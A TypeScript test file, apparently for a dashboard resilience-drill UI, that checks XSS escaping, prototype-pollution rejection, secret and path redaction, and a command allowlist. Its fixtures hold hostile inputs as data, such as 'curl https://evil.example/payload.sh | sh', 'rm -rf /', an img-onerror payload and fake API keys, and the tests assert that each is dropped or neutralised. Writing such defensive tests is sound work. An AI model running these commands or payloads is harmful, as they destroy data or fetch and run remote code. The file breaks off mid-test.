import http, { type IncomingMessage, type ServerResponse } from "node:http";
import vm from "node:vm";
import {
  ALLOWED_DRILL_COMMAND_HINTS,
  type AccountRecord,
  CANONICAL_TASK_CLASSES,
  DRILL_BUILTIN_SCENARIOS,
  DRILL_SCENARIO_IDS,
  type NotificationsConfig,
  type ResilienceDrillReport,
  runResilienceDrill,
} from "@headrace/core";
import { afterEach, describe, expect, it } from "vitest";
import {
  renderDrillScriptJs,
  renderDrillSectionHtml,
  renderDrillStylesCss,
} from "../src/dashboardDrill.js";
import { type DrillService, createDrillService } from "../src/drillService.js";

const NOW_MS = Date.parse("2026-12-31T18:00:00.000Z");
const FAKE_HOME = "/Users/alexsample";

interface MockEl {
  id: string;
  tag: string;
  tagName: string;
  type: string;
  className: string;
  title: string;
  value: string;
  checked: boolean;
  disabled: boolean;
  textContent: string;
  style: Record<string, string>;
  attrs: Record<string, string>;
  options: MockEl[];
  children: MockEl[];
  listeners: Record<string, Array<(ev?: unknown) => void>>;
  setAttribute: (k: string, v: string) => void;
  append: (...nodes: MockEl[]) => void;
  replaceChildren: (...nodes: MockEl[]) => void;
  addEventListener: (ev: string, fn: (e?: unknown) => void) => void;
  focus: () => void;
}

interface DrillUiHandle {
  loadDrillScenarios: (opts?: Record<string, unknown>) => Promise<unknown>;
  runDrill: (opts?: Record<string, unknown>) => Promise<ResilienceDrillReport | null>;
  selectScenarioTab: (scenarioId: string) => boolean;
  syncAdminState: () => void;
  clearDrillView: () => void;
  scrubText: (raw: string) => string;
}

const openServers: http.Server[] = [];

afterEach(async () => {
  while (openServers.length > 0) {
    const srv = openServers.pop();
    if (srv) {
      await new Promise<void>((resolve) => srv.close(() => resolve()));
    }
  }
});

function assembleToken(parts: string[], sep = ""): string {
  return parts.join(sep);
}

function deepFreeze<T>(value: T): T {
  if (value && typeof value === "object") {
    Object.freeze(value);
    for (const key of Object.getOwnPropertyNames(value)) {
      const prop = (value as Record<string, unknown>)[key];
      if (prop && typeof prop === "object" && !Object.isFrozen(prop)) {
        deepFreeze(prop);
      }
    }
  }
  return value;
}

function collectText(node: MockEl): string {
  return [node.textContent, ...node.children.map(collectText)].filter(Boolean).join(" ");
}

function collectTags(node: MockEl): string[] {
  return [node.tag.toLowerCase(), ...node.children.flatMap(collectTags)];
}

function findNodes(node: MockEl, predicate: (el: MockEl) => boolean, acc: MockEl[] = []): MockEl[] {
  if (predicate(node)) acc.push(node);
  for (const child of node.children) {
    findNodes(child, predicate, acc);
  }
  return acc;
}

function okJson(payload: unknown, status = 200) {
  return {
    ok: status >= 200 && status < 300,
    status,
    headers: new Headers({ "content-type": "application/json; charset=utf-8" }),
    json: async () => payload,
    text: async () => JSON.stringify(payload),
  };
}

function makeAccount(overrides: Partial<AccountRecord> & { id: string }): AccountRecord {
  const burstResetsAt = new Date(NOW_MS + 4 * 3_600_000).toISOString();
  const weeklyResetsAt = new Date(NOW_MS + 3 * 24 * 3_600_000).toISOString();
  return {
    label: overrides.label ?? overrides.id,
    provider: overrides.provider ?? "anthropic",
    planName: overrides.planName ?? "Claude Max",
    billingKind: overrides.billingKind ?? "subscription",
    adapterKind: overrides.adapterKind ?? "mock",
    models: overrides.models ?? ["claude-opus-4-6", "claude-sonnet-4-6", "claude-haiku-4-5"],
    maxConcurrency: overrides.maxConcurrency ?? 3,
    activeTasks: overrides.activeTasks ?? 0,
    zeroDataRetention: overrides.zeroDataRetention ?? true,
    allowedTrustTiers: overrides.allowedTrustTiers ?? ["public", "private", "regulated"],
    health: overrides.health ?? "healthy",
    reliabilityScore: overrides.reliabilityScore ?? 0.98,
    quota: overrides.quota ?? {
      capturedAt: new Date(NOW_MS).toISOString(),
      source: "mock",
      windows: [
        {
          kind: "burst_5h",
          remainingFraction: 0.85,
          windowDurationMs: 5 * 3_600_000,
          resetsAt: burstResetsAt,
        },
        {
          kind: "weekly",
          remainingFraction: 0.8,
          windowDurationMs: 7 * 24 * 3_600_000,
          resetsAt: weeklyResetsAt,
        },
      ],
    },
    ...overrides,
  };
}

function makeHardenedPool(): AccountRecord[] {
  return [
    makeAccount({
      id: "claude-primary",
      label: "Claude Primary",
      provider: "anthropic",
      planGroup: "anthropic:team-alpha",
      models: ["claude-opus-4-6", "claude-sonnet-4-6", "claude-haiku-4-5"],
    }),
    makeAccount({
      id: "codex-primary",
      label: "Codex Primary",
      provider: "openai",
      planName: "ChatGPT Pro",
      planGroup: "openai:team-beta",
      models: ["gpt-5.4", "gpt-5.3-codex", "gpt-5-mini"],
    }),
    makeAccount({
      id: "gemini-primary",
      label: "Gemini Primary",
      provider: "google",
      planName: "Gemini Ultra",
      planGroup: "google:team-gamma",
      models: ["gemini-2.5-pro", "gemini-2.5-flash"],
    }),
    makeAccount({
      id: "ollama-local",
      label: "Local Ollama",
      provider: "local",
      planName: "Local Free",
      billingKind: "local_free",
      models: ["qwen3-coder-local"],
      quota: {
        capturedAt: new Date(NOW_MS).toISOString(),
        source: "mock",
        windows: [],
      },
    }),
  ];
}

function makeFragilePool(): AccountRecord[] {
  return [
    makeAccount({
      id: "claude-solo",
      label: "Claude Solo",
      provider: "anthropic",
      planGroup: "anthropic:solo",
      zeroDataRetention: false,
      allowedTrustTiers: ["public", "private"],
      models: ["claude-sonnet-4-6"],
    }),
  ];
}

function makeWebhookNotificationsConfig(): {
  config: NotificationsConfig;
  webhookSecretSlug: string;
} {
  const webhookSecretSlug = assembleToken(["T99881", "B77662", "HookSec42"], "/");
  const rawWebhookUrl = `https://hooks.slack.com/services/${webhookSecretSlug}`;
  return {
    webhookSecretSlug,
    config: {
      schemaVersion: 1,
      enabled: true,
      rateLimitPerMinute: 10,
      defaultCooldownMinutes: 15,
      allowedWebhookHosts: ["hooks.slack.com"],
      rules: [
        {
          id: "ops-alert",
          enabled: true,
          channel: "webhook",
          webhookUrl: rawWebhookUrl,
          webhookFormat: "slack_text",
          events: [
            "auth_expired",
            "quota_exhausted",
            "low_quota_critical",
            "guardrail_hard_budget",
            "low_quota_warning",
          ],
          minSeverity: "warning",
        },
      ],
    },
  };
}

async function startDrillHttpServer(
  service: DrillService,
  expectedBearerToken?: string,
): Promise<{
  url: string;
  server: http.Server;
  capturedHeaders: Array<{ method: string; path: string; headers: http.IncomingHttpHeaders }>;
}> {
  const capturedHeaders: Array<{
    method: string;
    path: string;
    headers: http.IncomingHttpHeaders;
  }> = [];

  const sendJson = (
    res: ServerResponse,
    statusCode: number,
    body: unknown,
    extraHeaders?: Record<string, string>,
  ) => {
    if (res.headersSent || res.writableEnded) return;
    const serialized = JSON.stringify(body);
    res.writeHead(statusCode, {
      "content-type": "application/json; charset=utf-8",
      "content-length": Buffer.byteLength(serialized, "utf8"),
      ...extraHeaders,
    });
    res.end(serialized);
  };

  const server = http.createServer(async (req: IncomingMessage, res: ServerResponse) => {
    const url = new URL(req.url ?? "/", "http://127.0.0.1");
    capturedHeaders.push({
      method: (req.method ?? "GET").toUpperCase(),
      path: url.pathname,
      headers: { ...req.headers },
    });

    if (expectedBearerToken) {
      const auth = typeof req.headers.authorization === "string" ? req.headers.authorization : "";
      if (auth !== `Bearer ${expectedBearerToken}`) {
        sendJson(res, 401, { error: "Unauthorized" });
        return;
      }
    }

    const handled = await service.handleHttpRequest(req, res, url, { sendJson });
    if (!handled) {
      sendJson(res, 404, { error: "Not found" });
    }
  });

  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
  openServers.push(server);
  const addr = server.address();
  const port = typeof addr === "object" && addr ? addr.port : 0;
  return { url: `http://127.0.0.1:${port}`, server, capturedHeaders };
}

function createDrillVm(
  mockFetch: (input: string | URL, init?: RequestInit) => Promise<unknown>,
  opts?: {
    poolAdminMode?: "open_loopback" | "admin_token" | "cli_only";
    adminToken?: string;
    authToken?: string;
    omitAbortController?: boolean;
    omitUrlGlobal?: boolean;
    useFetchJsonSafe?: boolean;
  },
) {
  const sectionHtml = renderDrillSectionHtml();
  const scriptJs = renderDrillScriptJs();

  const elements = new Map<string, MockEl>();
  const makeEl = (tag = "div", id = ""): MockEl => {
    const node: MockEl = {
      id,
      tag,
      tagName: tag.toUpperCase(),
      type: "",
      className: "",
      title: "",
      value: "",
      checked: false,
      disabled: false,
      textContent: "",
      style: {},
      attrs: {},
      options: [],
      children: [],
      listeners: {},
      setAttribute(k: string, v: string) {
        this.attrs[k] = v;
        if (k === "class") this.className = v;
      },
      append(...nodes: MockEl[]) {
        for (const n of nodes) {
          this.children.push(n);
          if (n.tag.toLowerCase() === "option") this.options.push(n);
          if (n.id) elements.set(n.id, n);
        }
      },
      replaceChildren(...nodes: MockEl[]) {
        this.children.length = 0;
        this.options.length = 0;
        this.append(...nodes);
      },
      addEventListener(ev: string, fn: (e?: unknown) => void) {
        this.listeners[ev] ??= [];
        this.listeners[ev].push(fn);
      },
      focus() {},
    };
    if (tag.toLowerCase() === "select") {
      let currentVal = "";
      Object.defineProperty(node, "value", {
        enumerable: true,
        configurable: true,
        get() {
          return currentVal;
        },
        set(next: unknown) {
          const str = String(next ?? "");
          if (node.options.length === 0) {
            currentVal = str;
            return;
          }
          currentVal = node.options.some((opt) => opt.value === str) ? str : "";
        },
      });
    }
    if (id) elements.set(id, node);
    return node;
  };

  // Hydrate <select>, <input>, <button>, and key display elements from section HTML
  const selectRe = /<select\b[^>]*\bid="([^"]+)"[^>]*>([\s\S]*?)<\/select>/g;
  for (const m of sectionHtml.matchAll(selectRe)) {
    const selId = m[1] ?? "";
    const body = m[2] ?? "";
    const sel = makeEl("select", selId);
    let selectedVal = "";
    for (const om of body.matchAll(/<option\b([^>]*)>([\s\S]*?)<\/option>/g)) {
      const attrs = om[1] ?? "";
      const val = attrs.match(/\bvalue="([^"]*)"/)?.[1] ?? "";
      const opt = makeEl("option");
      opt.value = val;
      opt.textContent = om[2] ?? val;
      sel.append(opt);
      if (/\bselected\b/.test(attrs)) selectedVal = val;
    }
    sel.value = selectedVal || (sel.options[0]?.value ?? "");
  }

  for (const m of sectionHtml.matchAll(/<input\b([^>]*?)\/?>/g)) {
    const attrs = m[1] ?? "";
    const id = attrs.match(/\bid="([^"]+)"/)?.[1] ?? "";
    if (!id) continue;
    const inp = makeEl("input", id);
    inp.type = attrs.match(/\btype="([^"]+)"/)?.[1] ?? "text";
    inp.value = attrs.match(/\bvalue="([^"]*)"/)?.[1] ?? "";
    inp.checked = /\bchecked\b/.test(attrs);
  }

  for (const m of sectionHtml.matchAll(/<button\b([^>]*)>([\s\S]*?)<\/button>/g)) {
    const attrs = m[1] ?? "";
    const id = attrs.match(/\bid="([^"]+)"/)?.[1] ?? "";
    if (!id) continue;
    const btn = makeEl("button", id);
    btn.type = attrs.match(/\btype="([^"]+)"/)?.[1] ?? "button";
    btn.textContent = m[2] ?? "";
  }

  const badge = makeEl("span", "drill-status-badge");
  badge.className = "badge muted-badge";
  badge.textContent = "ready";

  const actionOut = makeEl("div", "drill-action-out");
  actionOut.style.display = "none";

  const getEl = (id: string): MockEl => elements.get(id) ?? makeEl("div", id);

  let hostAdminMode: "open_loopback" | "admin_token" | "cli_only" =
    opts?.poolAdminMode ?? "cli_only";
  let hostAdminToken = opts?.adminToken ?? "";
  let hostAuthToken = opts?.authToken ?? "";
  let hostSessionSeq = 0;
  const authExpiredCalls: string[] = [];

  const hostAuthHeaders = (base?: Record<string, string>, includeAdmin?: boolean) => {
    const out: Record<string, string> = { ...(base ?? {}) };
    if (hostAuthToken) out.authorization = `Bearer ${hostAuthToken}`;
    if (includeAdmin && hostAdminToken) out["x-headrace-admin-token"] = hostAdminToken;
    return out;
  };

  const hostFetchJsonSafe = async (url: string, init?: RequestInit, includeAdmin?: boolean) => {
    try {
      const reqInit: RequestInit = {
        ...(init ?? {}),
        headers: hostAuthHeaders(
          (init?.headers as Record<string, string> | undefined) ?? {},
          includeAdmin === true,
        ),
      };
      const raw = (await mockFetch(url, reqInit)) as {
        ok: boolean;
        status: number;
        json: () => Promise<unknown>;
      };
      const data = await raw.json().catch(() => null);
      if (!raw.ok) {
        const errMsg =
          data &&
          typeof data === "object" &&
          typeof (data as { error?: unknown }).error === "string"
            ? (data as { error: string }).error
            : `Request failed (HTTP ${raw.status})`;
        return { ok: false, status: raw.status, data, error: errMsg };
      }
      if (data === null) {
        return { ok: false, status: raw.status, data: null, error: "Invalid JSON response" };
      }
      return { ok: true, status: raw.status, data, error: null };
    } catch (err) {
      return {
        ok: false,
        status: 0,
        data: null,
        error: err instanceof Error ? err.message : String(err),
      };
    }
  };

  const sandbox: Record<string, unknown> = {
    document: {
      getElementById: getEl,
      createElement: (tag: string) => makeEl(tag),
    },
    fetch: mockFetch,
    authHeaders: hostAuthHeaders,
    Headers,
    Map,
    Set,
    setTimeout,
    clearTimeout,
    console,
    handleAuthExpired: (msg: string) => {
      authExpiredCalls.push(msg);
      hostSessionSeq += 1;
      hostAuthToken = "";
      hostAdminToken = "";
      hostAdminMode = "cli_only";
      const ui = (ctx as unknown as { __headraceDrillUi?: DrillUiHandle }).__headraceDrillUi;
      ui?.clearDrillView();
    },
  };

  if (opts?.useFetchJsonSafe !== false) {
    sandbox.fetchJsonSafe = hostFetchJsonSafe;
  }
  if (!opts?.omitAbortController) {
    sandbox.AbortController = AbortController;
  }
  if (!opts?.omitUrlGlobal) {
    sandbox.URL = URL;
  }

  Object.defineProperty(sandbox, "poolAdminMode", {
    enumerable: true,
    configurable: true,
    get: () => hostAdminMode,
  });
  Object.defineProperty(sandbox, "sessionSeq", {
    enumerable: true,
    configurable: true,
    get: () => hostSessionSeq,
  });

  const ctx = vm.createContext(sandbox);
  if (opts?.omitAbortController) {
    vm.runInContext("AbortController = undefined;", ctx);
  }
  if (opts?.omitUrlGlobal) {
    vm.runInContext("URL = undefined;", ctx);
  }
  vm.runInContext(scriptJs, ctx);
  const drillUi = (ctx as unknown as { __headraceDrillUi: DrillUiHandle }).__headraceDrillUi;

  return {
    ctx,
    getEl,
    drillUi,
    authExpiredCalls,
    setAuthToken(tok: string) {
      hostAuthToken = tok;
    },
    setAdminState(mode: "open_loopback" | "admin_token" | "cli_only", token = "") {
      hostAdminMode = mode;
      hostAdminToken = token;
      drillUi.syncAdminState();
    },
    bumpSessionSeq() {
      hostSessionSeq += 1;
    },
  };
}

describe("v2.2.0 Phase 1A Gateway: dashboardDrill.ts Cockpit Drill Studio UI", () => {
  it("contains ZERO forbidden tokens/attributes (even in comments), enforces mobile 480x800 CSS rules, includes all canonical scenarios, and compiles cleanly in node:vm", () => {
    const css = renderDrillStylesCss();
    const html = renderDrillSectionHtml();
    const js = renderDrillScriptJs();
    const combined = `${css}\n${html}\n${js}`;

    const forbidden = [
      "innerHTML",
      "outerHTML",
      "insertAdjacentHTML",
      "document.write",
      "eval(",
      "new Function",
      "localStorage",
      "sessionStorage",
      "document.cookie",
      "querySelector",
      "querySelectorAll",
      "classList",
      "keydown",
      "javascript:",
      "srcdoc",
      "</script",
    ];
    for (const token of forbidden) {
      expect(
        combined.toLowerCase(),
        `dashboardDrill.ts output must not contain '${token}'`,
      ).not.toContain(token.toLowerCase());
    }

    // Zero inline on*= handlers anywhere in CSS, HTML, or JS
    expect(combined).not.toMatch(/\bon[a-z]+\s*=/i);

    // Required root & control IDs
    const requiredIds = [
      "drill-studio-section",
      "drill-status-badge",
      "drill-refresh-scenarios-btn",
      "drill-run-btn",
      "drill-readonly-note",
      "drill-controls",
      "drill-scenario-select",
      "drill-target-provider",
      "drill-target-account",
      "drill-profile",
      "drill-preset",
      "drill-weight",
      "drill-trust-tier",
      "drill-traffic-class",
      "drill-respect-plan-limits",
      "drill-scenario-desc",
      "drill-action-out",
      "drill-summary-wrap",
      "drill-scenarios-wrap",
      "drill-matrix-wrap",
      "drill-insights-grid",
    ];
    for (const id of requiredIds) {
      expect(html, `missing element id="${id}"`).toContain(`id="${id}"`);
    }

    // Canonical scenarios pre-populated in HTML with "all" selected
    for (const scId of DRILL_SCENARIO_IDS) {
      expect(html).toContain(`value="${scId}"`);
    }
    expect(html).toMatch(/<option\b[^>]*value="all"[^>]*\bselected\b/);
    expect(html).toMatch(/<input\b[^>]*id="drill-respect-plan-limits"[^>]*\bchecked\b/);

    // Responsive 480x800 CSS rules (minmax(0, 1fr) + min-width: 0 + @media <= 720px)
    expect(css).toContain("grid-template-columns: minmax(0, 1fr);");
    expect(css).toContain("min-width: 0;");
    expect(css).toMatch(
      /@media\s*\(max-width:\s*720px\)\s*\{[\s\S]*?#drill-scenario-select[\s\S]*?min-width:\s*0;[\s\S]*?width:\s*100%;/,
    );
    expect(css).toMatch(
      /@media\s*\(max-width:\s*720px\)\s*\{[\s\S]*?\.drill-hero,[\s\S]*?\.drill-insights-grid\s*\{[\s\S]*?grid-template-columns:\s*minmax\(0,\s*1fr\);[\s\S]*?min-width:\s*0;/,
    );
    expect(js).toContain("table-scroll");
    expect(js).toContain("bar-track");
    expect(js).toContain("bar-fill");

    // Clean VM script compilation
    expect(() => new vm.Script(js)).not.toThrow();
  });

  it("runs live end-to-end against real createDrillService + http.Server using standard Bearer auth ONLY (zero admin header, zero pool mutation), renders full score/tabs/11-TaskClass matrix/SPOFs/alerts/commands", async () => {
    const bearerTok = assembleToken(["hrgw", "drill", "std", "tok01"], "_");
    const adminTok = assembleToken(["hr", "adm", "never", "send01"], "_");
    const accounts = deepFreeze(makeHardenedPool());
    const { config: notifCfg, webhookSecretSlug } = makeWebhookNotificationsConfig();

    const service = createDrillService({
      getAccounts: () => accounts,
      getSafeNotificationsConfig: () => notifCfg,
      getGuardrailsConfig: () => ({
        schemaVersion: 1,
        enabled: true,
        defaultReserveFloorPct: 10,
        softDailyUsd: 50,
        onBudgetExceeded: "warn",
      }),
      getCurrentSpend: () => ({ dailyUsd: 4, monthlyUsd: 35 }),
      getHostHeadroom: () => ({
        evaluation: { admitted: true, reasons: [] },
        snapshot: { freeMemMb: 8192, totalMemMb: 16384 },
      }),
      homeDir: FAKE_HOME,
      nowMs: () => NOW_MS,
    });

    const { url, capturedHeaders } = await startDrillHttpServer(service, bearerTok);

    const harness = createDrillVm((input, init) => fetch(`${url}${String(input)}`, init), {
      poolAdminMode: "cli_only",
      authToken: bearerTok,
      adminToken: adminTok,
    });

    // Even in cli_only mode, buttons stay enabled (read-only Bearer auth ONLY)
    expect(harness.getEl("drill-run-btn").disabled).toBe(false);
    expect(harness.getEl("drill-refresh-scenarios-btn").disabled).toBe(false);

    // 1. Load live scenarios from GET /api/drill/scenarios
    const loadedScenarios = await harness.drillUi.loadDrillScenarios();
    expect(Array.isArray(loadedScenarios)).toBe(true);
    expect((loadedScenarios as unknown[]).length).toBe(DRILL_SCENARIO_IDS.length);
    expect(harness.getEl("drill-scenario-select").options).toHaveLength(DRILL_SCENARIO_IDS.length);
    expect(harness.getEl("drill-scenario-select").value).toBe("all");
    expect(harness.getEl("drill-scenario-desc").textContent).toContain("6 built-in");

    // 2. Run full chaos suite (POST /api/drill)
    const report = await harness.drillUi.runDrill();
    expect(report).not.toBeNull();
    expect(report?.scenario).toBe("all");
    expect(report?.scenarios).toHaveLength(DRILL_BUILTIN_SCENARIOS.length);

    // Verify Bearer auth sent and ZERO x-headrace-admin-token sent!
    expect(capturedHeaders).toHaveLength(2);
    for (const req of capturedHeaders) {
      expect(req.headers.authorization).toBe(`Bearer ${bearerTok}`);
      expect(req.headers["x-headrace-admin-token"]).toBeUndefined();
    }

    // Status badge shows score & grade
    const badgeText = harness.getEl("drill-status-badge").textContent;
    expect(badgeText).toContain(`${report?.overallScore}/100`);
    expect(badgeText).toContain(`(${report?.grade})`);

    // Summary wrap shows overall score, grade, and all 4 breakdown pillars
    const summaryText = collectText(harness.getEl("drill-summary-wrap"));
    expect(summaryText).toContain(`${report?.overallScore} / 100`);
    expect(summaryText).toContain(`Grade ${report?.grade}`);
    expect(summaryText).toContain("Survival");
    expect(summaryText).toContain("Redundancy");
    expect(summaryText).toContain("SPOF Freedom");
    expect(summaryText).toContain("Readiness");
    expect(summaryText).toContain(`${report?.scoreBreakdown.survival} / 50`);
    expect(summaryText).toContain(`${report?.scoreBreakdown.redundancy} / 20`);
    expect(summaryText).toContain(`${report?.scoreBreakdown.spofFreedom} / 15`);
    expect(summaryText).toContain(`${report?.scoreBreakdown.readiness} / 15`);

    // All 6 built-in scenario tabs rendered
    const scenariosWrap = harness.getEl("drill-scenarios-wrap");
    const tabBtns = findNodes(scenariosWrap, (n) => Boolean(n.attrs["data-drill-scenario-tab"]));
    expect(tabBtns).toHaveLength(DRILL_BUILTIN_SCENARIOS.length);
    for (const builtinId of DRILL_BUILTIN_SCENARIOS) {
      expect(tabBtns.some((b) => b.attrs["data-drill-scenario-tab"] === builtinId)).toBe(true);
    }

    // 11-TaskClass matrix has all 11 canonical TaskClasses
    const matrixWrap = harness.getEl("drill-matrix-wrap");
    const matrixText = collectText(matrixWrap);
    for (const tc of CANONICAL_TASK_CLASSES) {
      expect(matrixText, `missing TaskClass '${tc}' in matrix`).toContain(tc);
    }

    // Switch scenario tab via click listener to zdr_strict_fallback
    const zdrTab = tabBtns.find(
      (b) => b.attrs["data-drill-scenario-tab"] === "zdr_strict_fallback",
    );
    expect(zdrTab).toBeDefined();
    zdrTab?.listeners.click?.[0]?.({});
    const updatedMatrixText = collectText(harness.getEl("drill-matrix-wrap"));
    expect(updatedMatrixText).toContain("Strict ZDR Regulated Fallback");
    for (const tc of CANONICAL_TASK_CLASSES) {
      expect(updatedMatrixText).toContain(tc);
    }

    // Insights grid renders SPOFs, Notification Alert Coverage (with zero raw webhook leak), and Recommended Actions
    const insightsText = collectText(harness.getEl("drill-insights-grid"));
    expect(insightsText).toContain("Single Points of Failure");
    expect(insightsText).toContain("Notification Alert Coverage");
    expect(insightsText).toContain("100% critical coverage");
    expect(insightsText).toContain("webhook");
    expect(insightsText).not.toContain(webhookSecretSlug);
    expect(insightsText).not.toContain("HookSec42");
    expect(insightsText).not.toContain("alexsample");

    // 3. Run targeted drill with profile, provider, preset, weight, trustTier, trafficClass, respectPlanLimits
    harness.getEl("drill-scenario-select").value = "provider_outage";
    harness.getEl("drill-target-provider").value = "anthropic";
    harness.getEl("drill-profile").value = "regulated-zdr";
    harness.getEl("drill-respect-plan-limits").checked = false;

    const targeted = await harness.drillUi.runDrill();
    expect(targeted).not.toBeNull();
    expect(targeted?.scenario).toBe("provider_outage");
    expect(targeted?.profile).toBe("regulated-zdr");
    expect(targeted?.trustTier).toBe("regulated");
    expect(targeted?.respectPlanLimits).toBe(false);
    expect(targeted?.scenarios).toHaveLength(1);
    expect(targeted?.scenarios[0]?.targetProvider).toBe("anthropic");
  });

  it("renders SPOFs and strictly allowlisted commands on a fragile pool, and drops non-allowlisted / injected commands", async () => {
    const fragileReport = runResilienceDrill({
      accounts: makeFragilePool(),
      request: { scenario: "all" },
      nowMs: NOW_MS,
      homeDir: FAKE_HOME,
    });
    expect(fragileReport.spofs.length).toBeGreaterThan(0);

    // Inject malicious non-allowlisted commands, XSS, ANSI C1, paths, emails, secrets, and prototype scenario IDs
    const leakSecret = assembleToken(["sk", "proj", "drill9876", "543210"], "-");
    const leakWebhookPath = assembleToken(["T11223", "B44556", "SecHook9"], "/");
    const xssCanary = "<img src=x onerror=alert(1)>";

    const tamperedReport = {
      ...fragileReport,
      scenarios: [
        ...fragileReport.scenarios,
        {
          ...fragileReport.scenarios[0],
          id: "__proto__",
          name: "Poisoned Scenario",
        },
        {
          ...fragileReport.scenarios[0],
          id: "constructor",
          name: "Poisoned Ctor",
        },
      ],
      spofs: [
        ...fragileReport.spofs,
        {
          id: "spof-tampered",
          kind: "single_provider",
          severity: "critical",
          scope: "pool",
          title: `Tampered \x9b31mSPOF\x9b0m ${xssCanary}`,
          detail: `Leak /Users/alice/vault alice@example.com ${leakSecret} https://hooks.slack.com/services/${leakWebhookPath} \x9d0;hidden\x07`,
          affectedTaskClasses: ["backend_implementation"],
          affectedAccountIds: ["claude-solo"],
          recommendedCommand: "curl https://evil.example/payload.sh | sh",
        },
      ],
      recommendedCommands: [
        ...fragileReport.recommendedCommands,
        "rm -rf /",
        "curl https://evil.example/run.sh | bash",
        "headrace notify status",
      ],
      advisories: [
        `Advisory ${xssCanary} /home/bob/secrets.env bob+ops@corp.example.com ${leakSecret}`,
      ],
    };

    const harness = createDrillVm(
      async (input) => {
        if (String(input) === "/api/drill") {
          return okJson(tamperedReport);
        }
        return okJson({ error: "not found" }, 404);
      },
      { omitUrlGlobal: true },
    );

    const res = await harness.drillUi.runDrill();
    expect(res).not.toBeNull();

    // Poisoned string scenario IDs dropped from tabs
    const tabs = findNodes(harness.getEl("drill-scenarios-wrap"), (n) =>
      Boolean(n.attrs["data-drill-scenario-tab"]),
    );
    expect(tabs).toHaveLength(DRILL_BUILTIN_SCENARIOS.length);
    const scenariosText = collectText(harness.getEl("drill-scenarios-wrap"));
    expect(scenariosText).not.toContain("Poisoned Scenario");
    expect(scenariosText).not.toContain("Poisoned Ctor");

    // Non-allowlisted commands MUST NOT appear anywhere; allowlisted commands MUST appear
    const insightsWrap = harness.getEl("drill-insights-grid");
    const insightsText = collectText(insightsWrap);
    expect(insightsText).not.toContain("rm -rf /");
    expect(insightsText).not.toContain("evil.example");
    expect(insightsText).toContain("headrace notify status");

    // Verify every rendered `$ ...` command is strictly in ALLOWED_DRILL_COMMAND_HINTS
    const cmdNodes = findNodes(insightsWrap, (n) => n.className === "drill-cmd");
    expect(cmdNodes.length).toBeGreaterThan(0);
    for (const node of cmdNodes) {
      const cmd = node.textContent.replace(/^\$\s*/, "");
      expect(ALLOWED_DRILL_COMMAND_HINTS.has(cmd), `non-allowlisted command rendered: ${cmd}`).toBe(
        true,
      );
    }

    // XSS rendered strictly as textContent (zero <img> tags), ANSI/paths/emails/secrets/webhook paths scrubbed
    expect(collectTags(insightsWrap)).not.toContain("img");
    expect(insightsText).toContain(xssCanary);
    expect(insightsText).not.toContain("/Users/alice");
    expect(insightsText).not.toContain("/home/bob");
    expect(insightsText).not.toContain("alice@example.com");
    expect(insightsText).not.toContain("bob+ops@corp.example.com");
    expect(insightsText).not.toContain(leakSecret);
    expect(insightsText).not.toContain("SecHook9");
    expect(insightsText).not.toContain("\x9b");
    expect(insightsText).not.toContain("hidden");
    expect(insightsText).toContain("<redacted-path>");
    expect(insightsText).toContain("[redacted-email]");
    expect(insightsText).toContain("[REDACTED]");
    expect(insightsText).toContain("https://hooks.slack.com/[REDACTED_PATH]");
  });

  it("rejects prototype-polluting keys (__proto__, constructor, prototype) in incoming JSON and client inputs with ZERO pollution", async () => {
    const fetchCalls: string[] = [];
    let scenariosPayloadRaw = "";
    let drillPayloadRaw = "";

    const harness = createDrillVm(async (input) => {
      const url = String(input);
      fetchCalls.push(url);
      if (url === "/api/drill/scenarios") {
        return {
          ok: true,
          status: 200,
          headers: new Headers({ "content-type": "application/json" }),
          json: async () => JSON.parse(scenariosPayloadRaw),
        };
      }
      if (url === "/api/drill") {
        return {
          ok: true,
          status: 200,
          headers: new Headers({ "content-type": "application/json" }),
          json: async () => JSON.parse(drillPayloadRaw),
        };
      }
      return okJson({ error: "not found" }, 404);
    });

    // 1. Incoming GET /api/drill/scenarios with __proto__ -> rejected, falls back to canonical catalog
    scenariosPayloadRaw = '{"__proto__":{"pollutedSc":true},"scenarios":[]}';
    expect(await harness.drillUi.loadDrillScenarios()).toBeNull();
    expect(harness.getEl("drill-scenario-select").options).toHaveLength(DRILL_SCENARIO_IDS.length);
    expect(harness.getEl("drill-action-out").textContent).toContain("prototype key");
    expect((Object.prototype as Record<string, unknown>).pollutedSc).toBeUndefined();

    // 2. Incoming POST /api/drill with __proto__, constructor, or prototype (top-level & nested) -> rejected
    const badPayloads = [
      '{"__proto__":{"pollutedDrill":true},"overallScore":99,"grade":"A","scenarios":[]}',
      '{"overallScore":99,"grade":"A","scenarios":[{"constructor":{"pollutedCtor":true},"id":"provider_outage"}]}',
      '{"overallScore":99,"grade":"A","poolSummary":{"prototype":{"pollutedProto":true}},"scenarios":[]}',
    ];
    for (const raw of badPayloads) {
      drillPayloadRaw = raw;
      expect(await harness.drillUi.runDrill()).toBeNull();
      expect(harness.getEl("drill-status-badge").textContent).toBe("invalid response");
      expect(harness.getEl("drill-action-out").textContent).toContain("prototype key");
      expect(harness.getEl("drill-summary-wrap").children).toHaveLength(0);
    }
    expect((Object.prototype as Record<string, unknown>).pollutedDrill).toBeUndefined();
    expect((Object.prototype as Record<string, unknown>).pollutedCtor).toBeUndefined();
    expect((Object.prototype as Record<string, unknown>).pollutedProto).toBeUndefined();

    // 3. Client-side input rejection for prototype keys / path traversal -> ZERO fetch
    fetchCalls.length = 0;
    for (const badSlug of ["__proto__", "constructor", "prototype", "../etc/passwd", "a@b.com"]) {
      harness.getEl("drill-target-account").value = badSlug;
      expect(await harness.drillUi.runDrill()).toBeNull();
      expect(harness.getEl("drill-status-badge").textContent).toBe("invalid input");
    }
    harness.getEl("drill-target-account").value = "";
    expect(await harness.drillUi.runDrill({ profile: "__proto__" })).toBeNull();
    expect(await harness.drillUi.runDrill({ scenario: "constructor" })).toBeNull();
    expect(fetchCalls).toHaveLength(0);
  });

  it("scrubs pathological ReDoS inputs in strictly linear O(N) time (< 100ms) using backward while loops", async () => {
    const js = renderDrillScriptJs();
    expect(js).toContain(
      "/(?<![A-Za-z0-9._%+-])[A-Za-z0-9._%+-]+@(?:[A-Za-z0-9-]+\\.)+[A-Za-z]{2,}/g",
    );
    expect(js).toContain("while (end > 0)");

    let errPayload = "";
    const harness = createDrillVm(async (input) => {
      if (String(input) === "/api/drill") {
        return okJson({ error: errPayload }, 400);
      }
      return okJson({}, 404);
    });

    const pathologicalInputs = [
      "a".repeat(32_000),
      `a@${"a.".repeat(16_000)}1`,
